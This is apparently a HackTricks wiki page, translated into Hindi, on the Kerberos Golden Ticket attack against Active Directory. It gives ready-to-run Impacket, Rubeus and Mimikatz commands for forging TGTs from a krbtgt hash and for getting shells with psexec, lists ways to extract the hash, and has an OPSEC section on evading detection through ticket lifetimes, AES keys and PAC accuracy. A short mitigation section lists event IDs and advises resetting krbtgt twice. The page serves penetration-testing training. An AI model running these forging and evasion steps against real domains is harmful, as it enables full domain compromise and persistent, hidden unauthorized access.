# <span class="translation-source-anchor" id="golden-ticket"></span>गोल्डन टिकट

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>गोल्डन टिकट

एक **गोल्डन टिकट** हमले में, **Active Directory (AD) के krbtgt खाते के NTLM हैश** का उपयोग करके किसी भी उपयोगकर्ता का रूप धारण करने वाला **एक वैध Ticket Granting Ticket (TGT) बनाया जाता है**। यह तकनीक विशेष रूप से लाभकारी है, क्योंकि इससे डोमेन के भीतर **रूप धारण किए गए उपयोगकर्ता के रूप में किसी भी सेवा या मशीन तक पहुँच** मिलती है। यह याद रखना बेहद ज़रूरी है कि **krbtgt खाते के क्रेडेंशियल अपने-आप कभी अपडेट नहीं होते**।<sup>[[1]](#references)</sup>

krbtgt खाते का **NTLM हैश प्राप्त** करने के लिए कई तरीकों का इस्तेमाल किया जा सकता है। इसे डोमेन के किसी भी Domain Controller (DC) पर मौजूद **Local Security Authority Subsystem Service (LSASS) प्रोसेस** या **NT Directory Services (NTDS.dit) फ़ाइल** से निकाला जा सकता है। इसके अलावा, **DCsync हमला करना** इस NTLM हैश को प्राप्त करने की एक और रणनीति है। इसे Mimikatz में **lsadump::dcsync मॉड्यूल** या Impacket की **secretsdump.py स्क्रिप्ट** जैसे टूल का उपयोग करके किया जा सकता है। यह रेखांकित करना ज़रूरी है कि इन कार्रवाइयों के लिए आम तौर पर **डोमेन एडमिन विशेषाधिकार या समान स्तर की पहुँच आवश्यक होती है**।<sup>[[2]](#references)</sup>

हालाँकि इस उद्देश्य के लिए NTLM हैश एक कारगर तरीका है, लेकिन परिचालन सुरक्षा के लिए **दृढ़ता से अनुशंसा की जाती है** कि टिकट **Advanced Encryption Standard (AES) Kerberos कुंजियों (AES128 और AES256) का उपयोग करके बनाएँ**। आधुनिक डोमेन में यह और भी महत्वपूर्ण है, क्योंकि **RC4 का इस्तेमाल धीरे-धीरे बंद किया जा रहा है** और Kerberos टेलीमेट्री में यह कहीं अधिक स्पष्ट रूप से दिखाई देता है।<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>आधुनिक टिकट बनाने के नोट्स

जब संभव हो, तो **पहले LDAP और SYSVOL से क्वेरी करें** , फिर मनगढ़ंत मानों के बजाय वास्तविक डोमेन नीति और उपयोगकर्ता PAC मानों का उपयोग करके टिकट बनाएँ:<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap` अधिक विश्वसनीय PAC बनाने के लिए उपयोगकर्ता, समूह, NetBIOS और नीति का डेटा DC से माँगता है।
- `/printcmd` प्राप्त PAC फ़ील्ड वाला एक ऑफ़लाइन कमांड लाइन प्रिंट करता है। यह तब उपयोगी है, जब आप बाद में LDAP को फिर से छुए बिना वही टिकट बनाना चाहें।
- `/extendedupndns` नए `UpnDns` PAC एलिमेंट जोड़ता है, जिनमें `samAccountName` और खाते का SID शामिल होता है।
- `/oldpac` नए `Requestor` और `Attributes` PAC बफ़र हटाता है; यह मुख्यतः पुराने परिवेशों के साथ संगतता की जाँच के लिए उपयोगी है, डिफ़ॉल्ट ट्रेडक्राफ़्ट के लिए नहीं।

Linux से, Impacket के हाल के संस्करण नए PAC स्ट्रक्चर जोड़ने और यथार्थवादी वैधता अवधि तय करने का भी समर्थन करते हैं:

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration` की इकाई **घंटे** है। डिफ़ॉल्ट अवधि **10 साल** है, जो संदेहास्पद है।
- `-extra-pac` नई `UPN_DNS` PAC जानकारी जोड़ता है।
- `-old-pac` पुराने PAC लेआउट को लागू करता है।
- `-extra-sid` तब उपयोगी है, जब PAC में अतिरिक्त SID की ज़रूरत हो (उदाहरण के लिए, चाइल्ड से पैरेंट तक विशेषाधिकार बढ़ाने के मामलों में, जिनका वर्णन [SID-History Injection](sid-history-injection.md) में किया गया है)।

**जब** आपने **गोल्डन टिकट इंजेक्ट कर लिया हो**, तो आप साझा फ़ाइलों **(C$)** तक पहुँच सकते हैं और सेवाएँ तथा WMI चला सकते हैं। इसलिए शेल पाने के लिए **psexec** या **wmiexec** का उपयोग किया जा सकता है (ऐसा लगता है कि winrm के ज़रिए शेल नहीं मिल सकता)।

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>आम पहचान प्रणालियों को चकमा देना

गोल्डन टिकट का पता लगाने के सबसे आम तरीकों में से एक है नेटवर्क पर **Kerberos ट्रैफ़िक का निरीक्षण करना**। डिफ़ॉल्ट रूप से, Mimikatz **TGT पर 10 साल की अवधि के लिए हस्ताक्षर करता है**, जो इसके साथ किए गए बाद के TGS अनुरोधों में असामान्य दिखाई देगा।

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

शुरुआती ऑफ़सेट, अवधि और अधिकतम नवीनीकरण (सभी मिनटों में) नियंत्रित करने के लिए `/startoffset`, `/endin` और `/renewmax` पैरामीटर इस्तेमाल करें।

```
Get-DomainPolicy | select -expand KerberosPolicy
```

दुर्भाग्य से, TGT की अवधि 4769 में लॉग नहीं होती, इसलिए आपको यह जानकारी Windows इवेंट लॉग में नहीं मिलेगी। हालाँकि, आप **पहले 4768 के बिना 4769 देखे जाने** का सहसंबंध पता लगा सकते हैं। **TGT के बिना TGS का अनुरोध करना संभव नहीं है**, और अगर TGT जारी किए जाने का कोई रिकॉर्ड नहीं है, तो हम अनुमान लगा सकते हैं कि इसे ऑफ़लाइन फ़र्ज़ी बनाया गया था।

**Windows के नए बिल्ड** में, इवेंट ID **4768** और **4769** **एन्क्रिप्शन प्रकार की कहीं बेहतर टेलीमेट्री** भी उपलब्ध कराते हैं। ऐसे डोमेन में **RC4 (`0x17`)** का इस्तेमाल करके बनाया गया फ़र्ज़ी TGT/TGS, जहाँ `krbtgt`, क्लाइंट और सेवाओं के पास पहले से AES कुंजियाँ हैं, कुछ साल पहले की तुलना में पहचानना बहुत आसान है। यह **AES-आधारित Golden Tickets** को प्राथमिकता देने और डोमेन की सामान्य Kerberos नीति से यथासंभव मेल बैठाने का एक और कारण है।

OPSEC से जुड़ी एक और समस्या है **PAC की सटीकता**। असंभव समूह सदस्यताओं वाले, नए PAC बफ़र अनुपस्थित होने वाले, या LDAP से मेल न खाने वाले खाता मेटाडेटा वाले टिकटों का पता लगाना तब आसान होता है, जब डिफ़ेंडर PAC की सामग्री को AD डेटा के विरुद्ध सत्यापित करते हैं। अगर आपको ऐसा TGT चाहिए जो सचमुच किसी DC द्वारा जारी किया हुआ लगे, तो यह देखें:

{{#ref}}
diamond-ticket.md
{{#endref}}

स्थायित्व की **पर्यावरण-संबंधी सीमाएँ** भी हैं। `krbtgt` खाते में **2 पासवर्डों का इतिहास** रखा जाता है, इसलिए पिछले कुंजी से हस्ताक्षरित फ़र्ज़ी TGT, **पहले** `krbtgt` रीसेट के बाद भी मान्य रह सकता है। इसीलिए डिफ़ेंडर Golden Tickets को अमान्य करने के लिए **`krbtgt` को दो बार रीसेट** करते हैं और रीसेट के बीच कम से कम डोमेन की अधिकतम टिकट अवधि तक इंतज़ार करते हैं।<sup>[[3]](#references)</sup>

इस जाँच से **बचने** के लिए डायमंड टिकट देखें।

### <span class="translation-source-anchor" id="mitigation"></span>बचाव

- 4624: खाता लॉगऑन
- 4672: व्यवस्थापक लॉगऑन
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

डिफ़ेंडर कुछ और छोटे उपाय भी कर सकते हैं: डिफ़ॉल्ट डोमेन व्यवस्थापक खाते जैसे संवेदनशील उपयोगकर्ताओं के लिए 4769 पर **अलर्ट सेट करें** , और उन डोमेन में **`krbtgt` के लिए RC4 के इस्तेमाल पर अलर्ट सेट करें** जहाँ आम तौर पर AES टिकट जारी किए जाते हैं।<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Kerberos (II): Kerberos पर हमला कैसे करें?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos: गोल्डन टिकट](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [AD फ़ॉरेस्ट रिकवरी - krbtgt पासवर्ड रीसेट करें | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft – सेवा खाता टिकट जारी करने के लिए Kerberos KDC के RC4 उपयोग का प्रबंधन कैसे करें (CVE-2026-20833)](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
